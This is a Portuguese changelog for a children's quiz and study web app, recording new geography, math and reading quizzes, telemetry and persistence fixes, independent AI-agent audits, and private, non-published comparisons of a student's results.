# Changelog

## 2026-12-02 — Geografia Y10: capítulos Indústria e Misturar tudo

- Prova `2026-12-geografia-y10` cobre agora o roteiro inteiro: capítulo Indústria (revoluções, fases do
  capitalismo, formas de produção; 24 fechadas + 3 abertas) e capítulo Misturar tudo (intercalada de 12
  questões sobre os 6 temas, cola de critérios). Total: 8 missões, 63 questões no arquivo.
- `build.mjs`: `banco_de.missoes` não copia questões abertas (a mistura é só recuperação fechada).
- Catálogo: `GEO.IND.*` com `EM13CHS401`, `bncc_conferida: false`.
- Verificação: validador 0 erros; build; 41/42 testes (falha pré-existente); navegador (aula, portão da
  ferramenta, mistura com 12 questões de 6 temas sem repetição consecutiva, 375 px sem rolagem, console limpo).

## 2026-12-02 — Perfil Y10 e prova de Geografia (capítulo Cidades)

- Motor: `prova.perfil` ("y5" padrão | "y10"). No y10: classe `perfil-y10`, tipografia de sistema,
  sem emojis (observador só no y10), confete, escudo, pausa sugerida, medalhas no HUD e XP visível;
  estado gravado igual (S.done destrava a missão seguinte). Letras A–E por índice.
- Tipo `aberta` (só y10): texto → checklist antes do modelo → resposta-modelo comentada → faixa da
  rubrica da escola → reescrita opcional. Fica fora do sorteio (aplicada no fim), fora da medalha
  e **não gera linha na planilha** (protege o "acerto sem apoio" do dashboard).
- Build: valida `perfil`, aberta (checklist, modelo, sem alternativas) e 5 alternativas no y10;
  balanceamento de gabarito com tamanho por perfil (antes, a 5ª alternativa dava NaN e pulava a
  checagem). `validar-conteudo.py` aceita 5 alternativas e pula abertas.
- Catálogo: `GEO.URB.*` e `GEO.IND.*`, BNCC nula.
- Prova `2026-12-geografia-y10` (Manuela + testes): capítulo Cidades com 4 missões e 36 questões.
  Missão de referência revisada por outro agente antes da expansão; cross-review do plano
  (Codex + Grok) em `tasks/cross-review-log.md`.
- Testes: 41/42; a falha restante ("sorteios reais… 46 questões") já existia antes desta mudança.
## 2026-10-14 — Prova de leitura: A queda dos moais

- Nova prova `2026-10-MOAIS-Y5` (`data/provas/2026-10-moais-y5.json`), curta, no formato da
  última: capítulo Aprender (4 missões com aula, ferramenta `investigar` e 3 desafios sorteados
  de 6) e capítulo Misturar (1 intercalada com cola, 8 questões). 20 questões por sessão, de 48.
- Temas: POR.LEI.GEN (novo: gêneros e sua função), POR.LEI.PERS, POR.LEI.CAUSA e POR.LEI.VOCAB;
  questões novas numeradas a partir de Q301 nos temas que já existiam.
- Fontes: material digital de apoio ao professor (Brinque-Book/CEDAC, 2021), que reproduz o
  folheto, a HQ e a notícia, e sinopses da editora. Livro e roteiro da professora não consultados;
  o desfecho não é cobrado e as páginas não são citadas (a edição Escarlate pode diferir).
- Verificação: validador 0 erros e 0 avisos; build OK; 42/42 testes; navegador em 375 px como
  Marco (teste): mapa em dois capítulos, aula fatiada, portão da ferramenta, dois toques,
  cartão de regra, +100 XP e linha de telemetria com 29 campos na fila local. Não publicado.

## 2026-09-22 — Segunda revisão do Codex na divisão (prova de Matemática 23/09)

- Colas das duas missões de mistura: acrescentado o caso 7 ÷ 2 (acabaram os algarismos e
  sobrou resto: pôr a vírgula no resultado se ainda não foi posta, zero no resto, continuar).
- Dica de DIVDEC.Q6 sem "dá para dividir"; fechamento de "Sobrou resto?" com a mesma condição
  do cartão. Gabaritos inalterados; build OK, 42/42 testes; cola conferida à mão em
  7 ÷ 2, 14,6 ÷ 4, 6,18 ÷ 3 e 3 ÷ 5 e no Jev (0,64 a 0,81 por caso).

## 2026-09-22 — Revisão do Codex aplicada à prova de Matemática 23/09

- Regra de divisão completada (baixar o próximo algarismo antes de acrescentar zero) nas
  colas, nos cartões das duas missões e nos passos de DIVDEC.Q10 e Q20; "não dá para
  dividir" trocado por "cabe zero vezes inteiras" (Q3, Q6, exemplo 8,28 ÷ 4).
- Aresta definida como linha entre duas faces; volume como espaço ocupado e capacidade
  como volume interno; "O volume desse cubo é 1 dm³"; medidas internas, em cm, na regra,
  no fechamento e nos enunciados de caixa de suco, aquário e caixa de presente.
- Explicação do distrator 2,4 L (DIVDEC.Q5) corrigida; "quociente" explicado na 1ª
  ocorrência; porcentagens escritas sempre "de" uma quantidade.
- Gabaritos, alternativas e exemplos inalterados (conferido contra o commit anterior);
  build OK, 42/42 testes; Jev: regra de divisão e aresta corretas (0,87 e 0,96).

## 2026-09-22 — Prova de Matemática 23/09: divisão, porcentagem e volume

- Nova prova `2026-09-MAT-Y5` (`data/provas/2026-09-matematica-y5.json`), em dois capítulos:
  Aprender (6 missões com aula, ferramenta `investigar` e banco de 10 questões) e Misturar
  (2 intercaladas com cola). 43 questões por sessão, sorteadas de 60 escritas à mão;
  refazer sorteia outras sem novo artefato.
- Temas novos no catálogo: MAT.NUM.DIVDEC, MAT.NUM.PORC, MAT.NUM.PORCVAL, MAT.GEO.VOL,
  MAT.GEO.CAP (BNCC a conferir). Fontes: post da professora e 8 vídeos indicados por Marco
  (transcrições lidas); divisão segue EF05MA08. Livro não consultado.
- Processo: especificação do supervisor; seis redatores independentes em paralelo, com
  validador de forma, recálculo por node e Jev (linguagem, dica, distrator, regra, tom);
  auditoria independente com seis lentes (três de matemática, ambiguidade, pedagogia com
  Jev, técnica); correções por seis agentes; auditoria final (matemática: zero achados;
  pedagogia: colas, repetições e telas ajustadas pelo supervisor).
- Verificação: build OK, 42/42 testes, sorteio simulado 100× por missão, navegação no
  navegador (escolha de pessoa, aula fatiada, portão da ferramenta, dois toques, linha de
  telemetria com 29 campos na fila local).

## 2026-09-15 — Análise de avaliações escolares na conversa

- Examinadas nove fotos fornecidas pelo responsável; separados acertos/erros visíveis,
  notas globais e hipóteses que a amostra não permite confirmar.
- Conferidos os exemplos de ordenação decimal, troco, múltiplos e frações.
- Limitação: várias fotos mostram apenas a abertura da avaliação; sem base para
  atribuir causa aos erros nem inferir evolução temporal ou perfil cognitivo.
- Entrega na conversa; sem armazenar notas individuais ou imagens no repositório,
  sem mudança no aplicativo, commit ou publicação. Registros anteriores preservados.

## 2026-09-11 — Versão 2 da pesquisa de harness, revisão 80/20

- Atualizado o mesmo `research/ai-harness-transcript-review.md` com cinco
  afirmações centrais, evidência favorável, contraponto/lacuna e decisão condicional.
  A tabela original dos nove vídeos foi preservada como referência ao final.
- Aplicado processo enxuto: critérios de conclusão, releitura dirigida de fontes
  já reunidas, uma revisão crítica independente e uma rodada de correções.
  O revisor recebeu afirmações e fontes, sem a justificativa do autor ou a v1.
- Incorporados contrapontos à simplificação indiscriminada, limites do revisor,
  ausência de demonstração geral de benefício líquido do Gauntlet e caráter
  hipotético do ganho de memória. Cada decisão inclui condições para revê-la.
- Explicitadas diferenças entre contexto separado e comparação cega, sucesso
  e parada; recomendação de preservar a melhor versão e verificar o conjunto.
- Verificação: cinco afirmações completas, tabela de fontes preservada, 31
  timestamps coerentes com os horários dos rótulos, nenhum marcador de trabalho
  incompleto e `git diff --check` aprovado. Sem nova coleta ampla ou benchmark;
  não se atribui ganho medido de desempenho à revisão editorial.
- Somente artefato e registros; sem alteração de instruções ou aplicativo,
  commit ou publicação. Trabalho anterior preservado.

## 2026-09-11 — Pesquisa em transcrições e entrevistas sobre harness

- Criado `research/ai-harness-transcript-review.md`, com nove vídeos, datas,
  contexto dos modelos, passagens localizáveis e recomendações de arquitetura/workflow.
  Exportadas legendas automáticas originais de quatro vídeos Maestros e cinco
  entrevistas/palestras: Boris Cherny (Lenny, Pragmatic Engineer e YC), Michael
  Bolin (Turing Post) e Dominik Kundel (AI Engineer). Leitura temática, sem audição integral.
- Confirmado o relato de redução de 80% do system prompt na fonte original:
  https://www.youtube.com/watch?v=qyPCVqFUyDo&t=269s (publicação 27/07/2026).
  Preservadas as ressalvas sobre comportamento do produto e controles de execução.
- Diferenciados skills/contexto, revisão iterativa, continuação e agendamento;
  Gauntlet tratado como opção condicionada à tarefa. Incluídos limites e ressalvas
  das demonstrações do canal e plano de comparação empírica ainda não executado.
- Verificação: auditoria independente sem erro bloqueante, conferência de datas
  e transcrições pela equipe, links temporais checados e `git diff --check`.
  Corrigida formulação que confundia custo do avaliador com perda de qualidade.
- Somente documento e registros de tarefa; alterações anteriores preservadas.
  Sem mudança nas instruções, no aplicativo, commit, publicação ou benchmark local.

## 2026-09-11 — Revisão temporal das práticas de harness

- Consolidadas datas exibidas diretamente nas descrições do YouTube: skills
  (`r11NfCSepTE`, 23/04/2026), auto-otimização (`p8iB3CU5J1E`, 18/07/2026),
  conselhos (`ZQIbgHsf_iE`, 09/08/2026) e Gauntlet (`BgXwUTyV0P4`, 11/08/2026).
- Confrontados os relatos do canal com fontes primárias: Anthropic, harness de
  24/03/2026 (https://www.anthropic.com/engineering/harness-design-long-running-apps),
  e OpenAI, revisão de skills e prompts de 11/09/2026
  (https://developers.openai.com/blog/rethinking-skills-and-prompts-for-gpt-6-astra).
- Diferenciadas simplificações relatadas por modelo de princípios persistentes;
  Gauntlet tratado como padrão complementar de avaliação, sem superioridade universal.
  Consulta à documentação atual de Agents API e subagentes; pesquisa independente.
- Entrega na conversa. Sem alteração de instruções, skills, aplicativo ou publicação;
  eficácia das adaptações no projeto ainda depende de comparação controlada local.

## 2026-09-10 — Pesquisa sobre arquitetura e workflow de IA

- Complemento solicitado: Gauntlet Loop não havia sido investigado na primeira
  síntese. Conferidos descrição e capítulos de https://www.youtube.com/watch?v=BgXwUTyV0P4
  e o guia primário https://somethingbig.ai/gauntlet-loop. Diferenciados referência
  concreta, crítico com contexto novo, inspeção do artefato e comparação cega.

- Canal Maestros da IA consultado diretamente no navegador; descrições e capítulos
  dos vídeos `r11NfCSepTE` (skills), `ZQIbgHsf_iE` (instruções e verificação) e
  `p8iB3CU5J1E` (memória e auto-otimização) conferidos. URLs no formato
  `https://www.youtube.com/watch?v=<id>`. Transcrições não disponíveis nesta consulta.
- Lido o material oficial https://resumeloopengineering.maestrosdaia.com/ e
  cruzados princípios com https://www.anthropic.com/engineering/equipping-agents-for-the-real-world-with-agent-skills
  e https://www.anthropic.com/engineering/building-effective-agents.
- Síntese entregue na conversa com práticas de contexto modular, critérios de
  conclusão, verificação, memória e complexidade proporcional. Revisão independente
  dos limites das atribuições; promessas numéricas de desempenho não validadas.
- Apenas registros de tarefa alterados, preservando alterações anteriores.
  Nenhuma implementação, teste do aplicativo, commit ou publicação neste escopo.

## 2026-09-10 — Organização das tarefas na interface do Codex

- Conferidos os históricos das seis tarefas com título genérico de revisão de
  segurança: sessões externas importadas, com escopos diferentes e execução concluída.
- Arquivadas as seis revisões, preservando seus históricos; as duas conversas de
  estrutura inicial receberam títulos que distinguem início e continuação.
- Lista consultada novamente: quatro tarefas do projeto visíveis, sem as revisões
  arquivadas. Organização da interface; sem alteração no aplicativo ou nas auditorias.

## 2026-09-09 — Terceira sessão no comparativo privado de Hugo

- Atualizado o mesmo HTML temporário externo ao repositório com a nova sessão,
  mantendo as anteriores, a fonte verificável e a opção de impressão.
- Consulta autenticada por intervalos do Sheets, conferência de duplicatas e
  revisão independente dos cálculos. Capítulos da mesma sessão separados sem
  contar como ocasiões distintas; ausência de tema diferenciada de erro.
- Comparação descritiva, com cobertura e versões explicitadas. Dados individuais
  permanecem apenas no artefato privado; nenhuma publicação ou mudança no aplicativo.
- Conferido no Chrome em 320, 390, 800 e 1280 px, incluindo números sem sobreposição,
  expansão da fonte, impressão e ausência de requisições externas ou erros de JavaScript.

## 2026-09-08 — Envio persistente com confirmação de gravação

- Diagnóstico: respostas online ficavam apenas em memória até uma falha de rede;
  a fila era apagada antes de o lote terminar. O modo `no-cors` não permitia
  distinguir gravação confirmada de erro do receptor. Falhas reproduzidas;
  não atribuídas automaticamente à ausência de uma sessão específica.
- Correção: salvar antes da rede, remover um evento por confirmação HTTP + JSON,
  enviar em série e tentar novamente após reconexão, retorno à página ou 30 segundos.
  Hidratar a união dos armazenamentos antes de sobrescrever a cascata; leitura
  temporariamente indisponível preserva a origem e agenda nova tentativa.
- IDs recebem sufixo aleatório para evitar falsa deduplicação entre abas;
  reenvios mantêm ID, identidade e horário originais. Sem mudança pedagógica.
- Verificação: 42 testes aprovados e oito páginas construídas. No Chrome,
  resposta offline persistiu após fechar/reabrir e foi confirmada pelo receptor
  real. Reenvio do mesmo evento de diagnóstico adulto foi deduplicado, sem linha
  adicional. Sem erros de JavaScript ou overflow em 390 px.
- Revisão independente de telemetria; dois ajustes na restauração/retry aplicados.
  Publicação usa o fluxo existente e o mesmo endereço. O receptor atual já aceita
  confirmação CORS; esta correção não depende de reimplantar o Apps Script.
- Limite: dados apenas em RAM numa aba antiga fechada não são reconstruídos.
  Confirmar uma sessão ainda não enviada exige acesso ao aparelho onde ocorreu.

## 2026-09-08 — Aba "Recentes" revertida

A aba de fórmula QUERY proposta para contornar o limite do leitor do Drive (~33 mil
caracteres a partir da primeira aba) foi rejeitada por Marco como remendo no produto e
revertida: `enviar.gs`, CLAUDE.md, guia e todo voltam ao estado anterior. O limite é do
caminho de leitura, não da planilha; neste ambiente não há ferramenta de leitura por
intervalo do Sheets (o Codex tem), nem navegador logado disponível. Enquanto isso, as
análises usam linhas coladas por Marco ou leitura pelo Codex.

Dashboard do dia: comparativo das duas sessões de 7/9 publicado como artefato privado,
no molde do comparativo de Language Arts.

## 2026-09-08 — Comparativo privado das sessões de Hugo

- Exportação com apresentação editorial em HTML independente na pasta temporária
  do sistema, fora do repositório. Sem bibliotecas ou requisições externas;
  dados consultáveis em seção recolhida e ação de impressão/PDF.
  Conferido no Chrome em 320, 390, 800 e 1280 px, incluindo legibilidade dos
  gráficos, expansão de detalhes, impressão e preservação dos indicadores.
- Leitura da planilha somente para consulta, com pessoa/data/sessão delimitadas,
  testes de adultos excluídos e conferência de unicidade dos eventos.
- Dashboard na conversa, fora do repositório: resultados, apoios registrados,
  medianas de tempos válidos, comparação por tema e detalhe verificável da fonte.
  Nenhum dado individual de desempenho inserido nos arquivos versionáveis.
- Revisores independentes conferiram os cálculos e as versões históricas: itens,
  quantidade, dificuldade e exposição ao ensino diferem entre as aplicações.
  Comparação apresentada como observação, sem diagnóstico ou atribuição causal.
- Conferência no Chrome em larguras de 360 e 736 px, temas claro/escuro, sem
  erros de JavaScript ou overflow horizontal; detalhes e fonte conferidos.
- Nenhuma alteração no motor, conteúdo, planilha ou publicação. Navegadores de
  teste encerrados; nenhum servidor iniciado. Somente registros desta tarefa
  alterados no repositório.

## 2026-09-08 — Trilha: oito achados da auditoria do Codex

Auditoria do Codex sobre `5158477`, tratada como hipóteses e reproduzida antes de mexer.
Todas as oito se confirmaram.

1. **Planilha sem capítulo até reimplantar o Apps Script** (alta). O servidor em
   produção tem 28 campos e descarta o 29º; como o reenvio é deduplicado por
   `evento_id`, as linhas gravadas antes da reimplantação ficam sem capítulo para
   sempre. Correção de código não existe: a ação é de Marco (reimplantar). Guia e
   plano passaram a dizer isso sem eufemismo; `Q1xx` identifica o capítulo 1, `Q2xx`
   fica ambíguo entre 2 e 3.
2. "Copiar resultados" também no mapa, quando há linhas locais: a tela final aparece
   uma vez só e o fallback manual não podia depender dela.
3. Medalhas quebram linha e encolhem no celular: 16 numa linha estouravam 390 px.
4. O cartão de fim de capítulo passa a ser desenhado pelo próprio mapa enquanto
   estiver pendente: abrir "Minhas pistas" ou trocar de tela não o apaga mais.
5. Tela final ganhou "Parar por hoje" ao lado de "Rever uma missão".
6. A importação de progresso legado lê pela mesma cascata do armazenamento
   (`window.storage`, `localStorage`, memória), não só pelo `localStorage`.
7. A importação virou incremental por origem: guarda quanto XP já foi creditado e
   quais medalhas já vieram, então uma aba antiga que continuar em uso ainda entrega
   o que fizer depois, sem somar duas vezes. O carimbo `true` da versão anterior é
   convertido sem recréditos.
8. O build passa a rejeitar uma questão própria com o id de uma cópia emprestada na
   mesma missão (checagem por objeto e por missão), provado com um JSON temporário.

Verificação: 31 testes (quatro novos de importação), oito páginas construídas, e no
navegador: cartão sobrevive às pistas e some ao continuar, "Copiar resultados" no
mapa, "Parar por hoje" na tela final, medalhas sem rolagem horizontal a 390 px.


## 2026-09-08 — Auditoria do commit 5158477

- Auditoria somente de leitura da implementação, com revisores separados para
  integração, persistência e pedagogia. Sem correção de código ou publicação.
- Os 28 testes existentes passaram. Os quatro endereços públicos responderam
  HTTP 200 com HTML idêntico; banco atual e conteúdo das 16 missões preservados.
- GET de diagnóstico do endpoint publicado confirmou 28 campos. O cliente novo
  envia o capítulo, mas o receptor antigo o descarta; mock confirmou que reenviar
  o mesmo evento após atualizar o receptor retorna duplicado, sem preencher o campo.
  Não foram enviados POSTs reais nem consultados resultados individuais.
- Cenários sintéticos no Chrome local: em 390 px o documento mede 458 px por causa
  das 16 medalhas; consultar pistas e voltar remove o cartão de capítulo; a tela
  final não oferece saída de descanso equivalente à revisão. Passagem 7→8 e
  preservação da pessoa funcionaram. Servidor local encerrado após a conferência.
- O build aceita colisão de questao_id dentro da missão quando coincide com um
  item emprestado; reproduzido em memória, sem alterar o banco real.
- Confirmado no navegador: após sair da primeira tela final e refazer uma missão,
  Copiar resultados permanece oculto e não há outra entrada de exportação no mapa.
- Revisão de persistência reproduziu em VM: importação ignora dados de
  window.storage e o carimbo único ignora avanços posteriores de uma aba legada.
  Esses cenários são condicionais; não se afirmou perda de progresso real da aluna.
- Findings entregues com referências de código. Somente todo/changelog alterados;
  plano, aplicação e dados de prova permanecem como no commit auditado.

## 2026-09-08 — Hugo: trilha em capítulos num artefato só

Implementação do plano `guides/student-progress-dashboard-plan.md` (Codex + revisão
final de Claude), autorizada por Marco em 08/09.

- **Conteúdo**: `data/provas/2026-09-hugo-trilha-y5.json` funde os encontros 1, 2 e 3
  em 16 missões e três capítulos (`capitulos` com `capitulo_id`, `funcao`, `contexto`
  e `recuperacao`), mantendo o `prova_id` do encontro 1 e todos os ids de missão e
  questão. Os três JSONs antigos saíram; `publication-routes.json` aponta os quatro
  nomes públicos para a trilha, então nenhum link quebra.
- **Motor**: mapa por capítulo (atual expandido, outros recolhidos, estado por ícone e
  palavra); concluir a última missão de um capítulo abre a primeira do seguinte no
  mesmo mapa; pausa da 2ª/4ª missão conta dentro do capítulo; cartão de fim de
  capítulo com pergunta de recuperação opcional e "Conferir uma possibilidade";
  "Parar por hoje" e "Continuar no mapa" com o mesmo peso; "Minhas pistas" reúne os
  cartões de regra das missões concluídas; tela final só uma vez, com "XP acumulado
  neste artefato", sem lista de erros antigos e com no máximo uma sugestão de releitura
  da última missão; importação idempotente do progresso legado dos encontros 2 e 3;
  fila legada das três provas anteriores. Correção achada no caminho: `rotulos()`
  quebrava com mais de dez missões.
- **Telemetria**: 29ª coluna `capitulo_id`; `contexto` vem da missão ou do capítulo.
  `enviar.gs` ganha o campo e `garantirCabecalho_`, que acrescenta a coluna numa aba
  existente. **Pendente de Marco: reimplantar o Apps Script**; até lá o servidor de 28
  campos ignora o 29º sem perder nada.
- **Build**: `capitulos` validados (contíguos, ids únicos, contexto no enum);
  `banco_de: {missoes}` interno com carimbo da missão de origem; duplicidade de
  `questao_id` liberada só para cópias emprestadas; `progresso_legado` validado.
- Guia do responsável, README e CLAUDE.md descrevem capítulos, cartão, pistas e a coluna 29.

Produção: JSON, rotas, Apps Script e docs por Claude; motor por agente Opus e build/testes
por agente Sonnet, em paralelo e em arquivos separados. Verificação: 27 testes, seis
builds (trilha, quatro rotas e provas antigas), e no navegador: cartão de capítulo,
"Parar por hoje", desbloqueio da missão 8, "Minhas pistas", tela final uma vez e volta
ao mapa com a nota de percurso concluído.
Auditoria independente (dois agentes Sonnet): 8 achados, todos corrigidos. O mais grave
era de publicação: o workflow só construía JSONs existentes, e os nomes antigos dos
encontros dariam 404 no próximo deploy; agora `scripts/build-all.mjs` gera provas e
rotas, e o workflow e o teste usam o mesmo script. Os demais: contagem de colunas na
documentação, cadeado reaproveitado no capítulo futuro, frase do intervalo no último
capítulo, placeholder no changelog.


## 2026-09-08 — Plano do painel infantil de evolução

- Visão final consolidada no mesmo plano após a revisão do Claude e análise
  adversarial técnica/pedagógica. Retirados histórico de rodadas e comparação
  infantil; mantidos progresso acumulado, capítulos, recuperação oral opcional
  com conferência, pistas e compatibilidade limitada dos dados existentes.
- Corrigidas premissas sobre ausência de dados no Sheets, banco interno por
  missão de origem, aliases, implantação prévia da 29ª coluna e frases do final.
  Recomendação de executor fundamentada em continuidade e preços-base oficiais,
  sem alegar comparação controlada entre modelos. Nenhum arquivo novo criado;
  sem alteração da aplicação ou publicação.
- Atualização a partir da conversa com Claude enviada por Marco: artefato único
  com 3 capítulos e 16 missões, mapa persistente autoral, transições internas,
  identidade mantida, pausas por capítulo e fechamento leve antes do painel final.
- Planejadas migração por pessoa, preservação da URL pública e de rotas antigas,
  contexto efetivo por missão e contrato de telemetria a discutir. Consulta
  independente de arquitetura incluiu o reuso de IDs de questão entre capítulos;
  critérios de aceitação e fases ajustados. Conferidas contagens no JSON,
  estrutura do Markdown e diff; nenhum código ou conteúdo de prova alterado.
- Documento `guides/student-progress-dashboard-plan.md` preparado para discussão
  com Claude: quatro blocos de encerramento, álbum de ideias e comparação factual
  por artefato e pessoa. Exemplos fictícios, sem dados individuais reais.
- Recompensas previsíveis por participação, apoios acolhidos, saída satisfatória
  e animação dispensável; referências primárias para orientar o feedback.
- Contrato proposto de histórico local separado da fila, rodadas e tentativas,
  versões, deduplicação, atualização de conteúdo e estados sem comparação.
- Revisões de pedagogia e arquitetura em paralelo. Incorporadas distinção entre
  estabilidade e dificuldade, data/hora original da resposta e política para
  atualização incompatível com uma rodada aberta.
- Entrega apenas documental. Nenhuma alteração de aplicação, build, commit ou
  publicação. Implementação aguarda a discussão solicitada pelo Marco.

## 2026-09-08 — Hugo: revisão pedagógica do Codex sobre a estrutura narrativa

O Codex auditou o commit `62ba9c9` e levantou seis hipóteses pedagógicas e duas
técnicas. Todas foram confirmadas e corrigidas; nada foi tratado como certo sem
reproduzir no código ou no conteúdo.

- **Clímax** deixa de ser "maior perigo" e passa a "momento de maior tensão, quando
  tudo pode virar", em cartões, aulas, cola do encontro 3, dicas e explicações. A
  cena dos trilhos continua sendo a resposta para Hugo, mas pelo critério certo.
- **Situação inicial** deixa de ser "antes de qualquer problema" (contradizia um Hugo
  já escondido) e vira "como encontramos os personagens, com as dificuldades que
  já existem". Cartão do encontro 2, cola do encontro 3, aulas e Q201 alinhados.
- **Desfecho ensinado antes de ser cobrado**: a aula do encontro 1 agora conta o
  final (família, palco da Academia, novo autômato que escreve o livro); o guia do
  responsável pede localizar essas páginas no livro.
- **Prática dos quatro marcos**: as missões de estrutura dos encontros 1 e 2 deixam
  de sortear 2 de 4 e aplicam as quatro questões, na ordem cenário → problema →
  clímax → desfecho. Encontros 1 e 2 passam a 16 questões; o 3 segue com 14. É a
  única missão sem sorteio; as alternativas continuam embaralhadas.
- **Variação no encontro 2**: Q203 passa a identificar o clímax numa cena inventada
  (transferência do conceito); Q204 pergunta o que muda do começo ao fim.
- **Exemplo de Isabelle** corrigido: "três frases", e a explicação separa ação,
  fato do começo e situação-problema.
- **BNCC**: o tema passa a EF35LP29 (cenário, personagem central, conflito,
  resolução), ainda `bncc_conferida: false`.
- **motor**: `isOpen` passa a considerar aberta toda missão já concluída. Inserir
  uma missão antes de outra não tranca mais uma medalha conquistada. Teste novo.
- **encontro 3**: o bloco ampliado com o tema novo ganhou id novo
  (`mistura-cenas-marcos-e3`), para uma conclusão antiga não valer pelo conteúdo novo.
- Testes ajustados (missão sem sorteio, totais por encontro) e arquivos editados por
  script devolvidos a LF: o teste do payload fatia o motor por `
` e quebrava com CRLF.

Verificação: validador sem erros, build dos quatro HTMLs e da prova original, 18
testes, e no navegador: progresso simulado com Causa concluída antes da inserção
continua aberto com medalha; a missão nova aplica os quatro desafios na ordem.
Auditoria independente da rodada (Sonnet): 5 achados, todos corrigidos: cartão de
enredo ainda dizia "maior perigo"; cartões da prova original e do encontro 1 sem
"situação inicial"; "maior perigo" no enunciado de Q104; exemplo de Isabelle repetido
nos dois encontros (o do encontro 2 passou a Georges); enunciado de Q203 encadeado demais.


## 2026-09-07 — Hugo: estrutura narrativa a pedido da psicopedagoga

A psicopedagoga da Alícia testou o encontro 1 (perfil "Fernanda (teste)") e pediu
que toda proposta sobre livro cubra enredo, personagens principais,
situação-problema, cenário, clímax e desfecho. Enredo e personagens já tinham
missão; os outros quatro não apareciam nomeados em nenhum arquivo de Hugo.

- **catálogo**: tema `POR.LEI.ESTR` (estrutura narrativa, EF35LP26, `bncc_conferida: false`).
- **prova original** (`2026-09-hugo-cabret-y5.json`, fonte histórica, não publicada
  pela rota atual): missão "O painel de partidas" em 3ª posição, ferramenta `montar`
  com três itens (os quatro marcos; a noite do clímax; o desfecho até o novo
  autômato), banco de 7 questões `POR.LEI.ESTR.Q1–Q7`, sorteio [1,2,3]. Passa a
  7 missões e 21 questões por sessão.
- **encontros 1 e 2**: missões `estrutura-e1` e `estrutura-e2` (ferramenta
  `investigar`, dois exemplos cada), questões `Q101–Q104` e `Q201–Q204`. Cada
  encontro passa a 7 missões e 14 questões; pausas continuam após a 2ª e a 4ª.
- **encontro 3**: `mistura-cenas-e3` sorteia também do tema novo (banco do
  encontro 2) e ganha o critério na cola. Total do encontro: 14 questões.
- **vocabulário nos itens existentes**: "clímax" em SEQ.Q7, "desfecho" em SEQ.Q6 e
  SEQ.Q203, marcos na "Dica de prova" da missão de enredo. IDs preservados: a
  exigência das questões não mudou.
- Guia da sequência, README e teste de sorteio atualizados para 7 temas / 14 questões.

Produção: dois redatores em paralelo (Sonnet), revisão minha antes da mesclagem
(regra ambígua, distrator inventado, dica e enunciado que entregavam a resposta,
inconsistência entre ficha do montar e a questão de desfecho). Auditoria
independente em duas frentes (fatos/coerência e didática/vazamentos):
17 achados, todos corrigidos. Fatos (3): "situação inicial" cobrada no encontro 2
sem constar do cartão e da cola; três distratores que inventavam fatos, trocados
por confusões entre elementos reais; "próximos" impreciso em SEQ.Q203. Didática
(14): exemplos da ferramenta `investigar` que repetiam quase palavra por palavra
a resposta de Q101, Q201 e Q202 (reescritos com cenas de Isabelle e dos relógios);
andaime de SEQ.Q6 que entregava a ordem pronta (virou perguntas); alternativa
correta de desfecho mais longa que os distratores em Q4, Q104 e Q204; dicas de Q5
e Q202 que entregavam o raciocínio; distrator defensável em Q1; Q4 e Q6 apoiadas
no mesmo fato (Q4 passou a família + homenagem); aula do encontro 2 em duas telas;
cartões em três linhas; cola do encontro 3 enxugada.

Verificação: validador de conteúdo (0 erros nos quatro arquivos), build dos
quatro HTMLs e da prova original por cópia temporária, 17 testes aprovados,
encontro 1 e prova original conferidos no navegador (3 telas de aula, portão da
ferramenta, fechamento, cartão de regra e primeira questão).


## 2026-09-07 — Botão anterior e identidade mantida entre encontros

O botão anterior agora tem o mesmo tamanho, contraste e comportamento visual
do próximo. Na navegação pelos dois botões, a pessoa selecionada é repassada
ao encontro de destino por uma passagem de uso único na mesma aba, válida por
um minuto. Nome ausente da prova, destino diferente, passagem inválida ou falha
de armazenamento devolvem à escolha normal. Abertura independente e recarga
continuam pedindo a pessoa; o controle "trocar" permanece disponível.

A identidade ativa fica na página: uma escolha em outra aba não muda a autoria
de seus eventos. O progresso continua separado por prova e pessoa. O CLAUDE.md
registra a exceção de navegação solicitada por Marco.

Verificação: 17 testes e sete builds aprovados; auditor independente sem achados.
No navegador, conferidos avanço e retorno sem nova escolha, retomada do progresso
do encontro anterior, troca explícita de pessoa, reabertura com escolha e botões
em 390 e 1100 px, inclusive no modo foco. Publicação no mesmo endereço do Pages.

## 2026-09-07 — Próximo encontro com mais destaque

A pedido de Marco, o link de avanço no mapa e no encerramento ganhou aparência
de botão: fundo verde escuro, texto branco maior, altura mínima de 54 px e
largura completa no celular. Foco de teclado explícito e destaque preservado
no modo foco. O link anterior mantém aparência secundária.

Verificação: navegador em 390 e 1100 px, sem rolagem horizontal, modo foco e
navegação para o encontro 2 conferidos; builds e os 12 testes existentes aprovados.
Publicação pelo workflow do Pages no mesmo endereço de Hugo.

## 2026-09-07 — Substituição de Hugo preservando o link público

Marco autorizou publicar e manter o endereço
`https://mattusca.github.io/missao-estudos/2026-09-hugo-cabret-y5.html`.
O build usa `data/publication-routes.json` para gerar nesse caminho o conteúdo
do encontro 1, sem redirecionamento e sem duplicação do JSON. A fonte histórica
permanece preservada, e o novo `prova_id` mantém o progresso separado do teste
anterior. O índice apresenta essa entrada uma vez; o encontro 2 retorna para
o endereço compartilhado. Guias e README refletem a substituição.

Doze testes locais aprovados, incluindo igualdade entre os HTMLs do endereço
antigo e do primeiro encontro, navegação de volta e identidade do progresso.
O auditor independente identificou uma fila offline que ficaria sem reenvio
após a troca de identidade. Corrigido: o encontro 1 migra os eventos antigos,
deduplica por identidade e só remove a origem após gravar a nova fila. Uma falha
de armazenamento preserva a origem. A correção foi rechecada e aprovada pelo auditor.
A implantação usa o workflow existente com o segredo de telemetria.
Publicado no commit `1c33536`: [Action concluído com sucesso](https://github.com/mattusca/missao-estudos/actions/runs/34146074968).
As três páginas responderam HTTP 200 com as identidades, os links e a configuração
de telemetria esperados. O endereço original foi aberto no navegador e o mapa do
primeiro encontro foi conferido visualmente com Marco (teste), sem enviar respostas.
Resta ao responsável conferir o acesso no aparelho usado para estudar.

## 2026-09-07 — Hugo: ensino, aplicação e recuperação em três encontros

Implementada, com autorização de Marco, sequência para 07–08/09 antes da prova
de 09/09. Cada novo arquivo tem `prova_id` próprio e 12 questões. Encontros 1 e 2
trabalham os seis temas em blocos, com 24 questões inéditas cada; o terceiro
mistura três temas por missão e usa o banco do segundo, preservando identidades.
O uso do terceiro encontro depende de base e disposição, não do placar.
O roteiro `guides/hugo-study-sequence.md` orienta leitura do livro, conversa
breve, intervalos e ajustes após a leitura do próximo log. Não há adaptação automática.

Conteúdo escrito por agente Sol e implementação delimitada por Terra, em paralelo.
